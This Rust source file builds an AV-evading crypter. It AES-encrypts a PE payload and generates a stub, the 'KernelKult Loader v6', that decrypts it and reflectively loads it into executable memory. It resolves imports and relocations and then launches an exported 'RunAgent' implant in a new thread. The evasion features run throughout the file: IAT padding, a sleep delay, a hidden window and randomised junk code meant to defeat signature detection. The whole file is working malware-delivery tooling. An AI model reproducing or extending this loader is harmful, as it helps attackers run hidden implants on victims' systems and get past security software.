use rand::RngCore;

pub struct PayloadEncryptor {
    pub key: [u8; 32],
    pub nonce: [u8; 12],
}

impl PayloadEncryptor {
    pub fn new() -> Self {
        let mut key = [0u8; 32];
        let mut nonce = [0u8; 12];
        let mut rng = rand::thread_rng();
        rng.fill_bytes(&mut key);
        rng.fill_bytes(&mut nonce);
        Self { key, nonce }
    }

    pub fn encrypt(&self, payload: &[u8]) -> Vec<u8> {
        use aes_gcm::{aead::{Aead, KeyInit}, Aes256Gcm, Nonce};
        let cipher = Aes256Gcm::new_from_slice(&self.key).unwrap();
        let nonce = Nonce::from_slice(&self.nonce);
        cipher.encrypt(nonce, payload).expect("Failed to encrypt payload")
    }

    fn calc_hash(name: &str) -> u32 {
        let mut hash: u32 = 5381;
        for c in name.chars() {
            hash = (hash.wrapping_shl(5)).wrapping_add(hash).wrapping_add(c as u32);
        }
        hash
    }

    pub fn generate_stub_source(&self, encrypted_payload: &[u8]) -> String {
        let key_str     = format!("{:?}", self.key);
        let nonce_str   = format!("{:?}", self.nonce);
        let payload_str = format!("{:?}", encrypted_payload);
        let junk_code   = self.generate_junk_code(12);

        // ----------------------------------------------------------------
        // KernelKult Loader v6 — Stable Reflective PE Injection
        // ----------------------------------------------------------------
        let stub_template = r#"
// KernelKult Loader v6 - Stable Reflective PE Injection
#![windows_subsystem = "windows"]
#![allow(unused, non_snake_case, non_upper_case_globals)]

use aes_gcm::{aead::{Aead, KeyInit}, Aes256Gcm, Nonce};
use windows_sys::Win32::System::Memory::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::Foundation::*;

const KEY:     [u8; 32] = {{KEY}};
const NONCE:   [u8; 12] = {{NONCE}};
const PAYLOAD: &[u8]    = &{{PAYLOAD}};

// IAT Padding - populates import table with benign DLLs
#[link(name = "user32")]
extern "system" { fn GetProcessWindowStation() -> isize; }
#[link(name = "gdi32")]
extern "system" { fn GetDeviceCaps(h: isize, i: i32) -> i32; }

#[inline(always)]
fn pad_iat() {
    unsafe {
        let _ = GetProcessWindowStation();
        let _ = GetDeviceCaps(0, 0);
    }
}

#[inline(never)]
fn jitter() {
    unsafe { Sleep(5000); }
}

fn main() {
    pad_iat();
    jitter();
    {{J0}}
    let cipher = Aes256Gcm::new_from_slice(&KEY).unwrap();
    let nonce  = Nonce::from_slice(&NONCE);
    {{J1}}
    if let Ok(pe_data) = cipher.decrypt(nonce, PAYLOAD) {
        {{J2}}
        stealth_execute(&pe_data);
    }
}

fn stealth_execute(payload: &[u8]) {
    {{J3}}

    // DEBUG TRACE — writes to C:\Users\Public\kult_trace.txt
    use std::fs::OpenOptions;
    use std::io::Write as IoWrite;
    let mut log_file = OpenOptions::new().create(true).append(true)
        .open("C:\\Users\\Public\\kult_trace.txt").ok();
    macro_rules! log {
        ($($arg:tt)*) => {
            if let Some(ref mut f) = log_file {
                let _ = writeln!(f, $($arg)*);
            }
        }
    }
    log!("===================\n[1] L-PROT REFLECTIVE LOADER v6 START");

    unsafe {
        // ----------------------------------------------------------
        // 2. Parse PE headers
        // ----------------------------------------------------------
        macro_rules! r16 { ($d:expr, $o:expr) => { u16::from_le_bytes([$d[$o], $d[$o+1]]) }; }
        macro_rules! r32 { ($d:expr, $o:expr) => { u32::from_le_bytes([$d[$o], $d[$o+1], $d[$o+2], $d[$o+3]]) }; }
        macro_rules! r64 { ($d:expr, $o:expr) => { u64::from_le_bytes([$d[$o],$d[$o+1],$d[$o+2],$d[$o+3],$d[$o+4],$d[$o+5],$d[$o+6],$d[$o+7]]) }; }

        let e_lfanew          = r32!(payload, 0x3C) as usize;
        let opt_hdr           = e_lfanew + 24;
        let preferred_base    = r64!(payload, opt_hdr + 24) as usize;
        let size_of_image     = r32!(payload, opt_hdr + 56) as usize;
        let size_of_headers   = r32!(payload, opt_hdr + 60) as usize;
        let entry_rva         = r32!(payload, opt_hdr + 16) as usize;
        let num_sections      = r16!(payload, e_lfanew + 6) as usize;
        let size_opt_hdr      = r16!(payload, e_lfanew + 20) as usize;
        let sec_hdr_base      = e_lfanew + 24 + size_opt_hdr;

        // ----------------------------------------------------------
        // 3. Allocate memory
        // ----------------------------------------------------------
        let mut image_mem = VirtualAlloc(
            preferred_base as *const _,
            size_of_image,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        );
        if image_mem.is_null() {
            image_mem = VirtualAlloc(
                std::ptr::null(),
                size_of_image,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            );
        }
        if image_mem.is_null() { return; }

        // ----------------------------------------------------------
        // 4. Copy sections
        // ----------------------------------------------------------
        std::ptr::copy_nonoverlapping(payload.as_ptr(), image_mem as *mut u8, size_of_headers);
        for i in 0..num_sections {
            let sh       = sec_hdr_base + i * 40;
            let vaddr    = r32!(payload, sh + 12) as usize;
            let raw_size = r32!(payload, sh + 16) as usize;
            let raw_off  = r32!(payload, sh + 20) as usize;
            if raw_size == 0 { continue; }
            let dest = (image_mem as usize + vaddr) as *mut u8;
            std::ptr::copy_nonoverlapping(payload.as_ptr().add(raw_off), dest, raw_size);
        }

        // ----------------------------------------------------------
        // 5. Relocations
        // ----------------------------------------------------------
        let delta = image_mem as isize - preferred_base as isize;
        if delta != 0 {
            let reloc_rva  = r32!(payload, opt_hdr + 152) as usize;
            let reloc_size = r32!(payload, opt_hdr + 156) as usize;
            if reloc_rva != 0 && reloc_size > 0 {
                let mut off = 0usize;
                while off < reloc_size {
                    let page_rva   = r32!(payload, reloc_rva + off) as usize;
                    let block_size = r32!(payload, reloc_rva + off + 4) as usize;
                    if block_size < 8 { break; }
                    let nentries   = (block_size - 8) / 2;
                    for j in 0..nentries {
                        let entry  = r16!(payload, reloc_rva + off + 8 + j * 2);
                        let type_  = entry >> 12;
                        let roff   = (entry & 0xFFF) as usize;
                        if type_ == 10 {
                            let patch = (image_mem as usize + page_rva + roff) as *mut isize;
                            *patch = patch.read_unaligned() + delta;
                        }
                    }
                    off += block_size;
                }
            }
        }

        // ----------------------------------------------------------
        // 6. IAT
        // ----------------------------------------------------------
        let imp_rva  = r32!(payload, opt_hdr + 120) as usize;
        let imp_size = r32!(payload, opt_hdr + 124) as usize;
        if imp_rva != 0 && imp_size > 0 {
            let mut desc_va = image_mem as usize + imp_rva;
            loop {
                let name_rva   = *(( desc_va + 12) as *const u32) as usize;
                let ilt_rva    = *(( desc_va     ) as *const u32) as usize;
                let iat_rva    = *(( desc_va + 16) as *const u32) as usize;
                if name_rva == 0 { break; }

                let dll_ptr = (image_mem as usize + name_rva) as *const u8;
                let dll     = LoadLibraryA(dll_ptr);
                if dll == 0 {
                    desc_va += 20;
                    continue;
                }

                let lookup_rva = if ilt_rva != 0 { ilt_rva } else { iat_rva };
                let mut slot   = 0usize;
                loop {
                    let thunk_ptr  = (image_mem as usize + lookup_rva + slot * 8) as *const u64;
                    let thunk_val  = thunk_ptr.read_unaligned();
                    if thunk_val == 0 { break; }

                    let fn_ptr = if thunk_val >> 63 == 1 {
                        GetProcAddress(dll, (thunk_val & 0xFFFF) as *const u8)
                    } else {
                        GetProcAddress(dll, (image_mem as usize + thunk_val as usize + 2) as *const u8)
                    };

                    let iat_entry = (image_mem as usize + iat_rva + slot * 8) as *mut u64;
                    *iat_entry = fn_ptr.map(|f| f as u64).unwrap_or(0);
                    slot += 1;
                }
                desc_va += 20;
            }
        }

        // ----------------------------------------------------------
        // 7. Resolve "RunAgent" export and Launch
        // ----------------------------------------------------------
        let mut run_agent_addr: usize = 0;
        let exp_rva  = r32!(payload, opt_hdr + 112) as usize;
        let exp_size = r32!(payload, opt_hdr + 116) as usize;

        if exp_rva != 0 && exp_size > 0 {
            let exp_dir    = (image_mem as usize + exp_rva);
            let n_names    = *((exp_dir + 24) as *const u32) as usize;
            let addr_funcs = *((exp_dir + 28) as *const u32) as usize;
            let addr_names = *((exp_dir + 32) as *const u32) as usize;
            let addr_ords  = *((exp_dir + 36) as *const u32) as usize;

            for i in 0..n_names {
                let name_rva = *((image_mem as usize + addr_names + i * 4) as *const u32) as usize;
                let name_ptr = (image_mem as usize + name_rva) as *const i8;
                let mut match_ = true;
                let target = b"RunAgent\0";
                for j in 0..target.len() {
                    if *(name_ptr.add(j) as *const u8) != target[j] {
                        match_ = false;
                        break;
                    }
                }
                if match_ {
                    let ord = *((image_mem as usize + addr_ords + i * 2) as *const u16) as usize;
                    let func_rva = *((image_mem as usize + addr_funcs + ord * 4) as *const u32) as usize;
                    run_agent_addr = image_mem as usize + func_rva;
                    break;
                }
            }
        }

        if run_agent_addr == 0 {
            run_agent_addr = image_mem as usize + entry_rva;
        }

        type RunAgentFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
        let entry_fn: RunAgentFn = std::mem::transmute(run_agent_addr);

        log!("[SUCCESS] Launching agent at {:#x}", run_agent_addr);
        let thread = CreateThread(std::ptr::null(), 0, Some(entry_fn), std::ptr::null_mut(), 0, std::ptr::null_mut());
        if thread != 0 {
            WaitForSingleObject(thread, 0xFFFFFFFF);
        }
    }
}

{{JFUNCS}}
"#;

        stub_template
            .replace("{{KEY}}",     &key_str)
            .replace("{{NONCE}}",   &nonce_str)
            .replace("{{PAYLOAD}}", &payload_str)
            .replace("{{J0}}",  &junk_code[0])
            .replace("{{J1}}",  &junk_code[1])
            .replace("{{J2}}",  &junk_code[2])
            .replace("{{J3}}",  &junk_code[3])
            .replace("{{JFUNCS}}", &self.generate_junk_functions())
    }

    fn generate_junk_code(&self, count: usize) -> Vec<String> {
        let mut rng = rand::thread_rng();
        let mut junk = Vec::new();
        for _ in 0..count {
            let val: u32 = rand::Rng::gen(&mut rng);
            let op = match rand::Rng::gen_range(&mut rng, 0..5) {
                0 => format!("let mut _x = {}u32; _x = _x.wrapping_add({}u32);", val, rand::Rng::gen::<u32>(&mut rng)),
                1 => format!("let _y = \"{:x}\".to_string();", val),
                2 => "junk_fn_math_check();".to_string(),
                3 => "junk_fn_string_manip();".to_string(),
                4 => format!("for i in 0..{} {{ let _ = i * {}; }}", rand::Rng::gen_range(&mut rng, 5..15), rand::Rng::gen_range(&mut rng, 2..5)),
                _ => "()".to_string(),
            };
            junk.push(op);
        }
        junk
    }

    fn generate_junk_functions(&self) -> String {
        r#"
fn junk_fn_math_check() -> u64 {
    let mut x: u64 = 0xDEADBEEF;
    for i in 0..100u64 { x = x.wrapping_mul(i.wrapping_add(1)).wrapping_add(0xCAFEBABE); }
    x
}

fn junk_fn_string_manip() -> usize {
    let s = "KernelKult_stealth_operation_v5";
    s.chars().filter(|c| c.is_alphabetic()).count()
}
"#.to_string()
    }
}
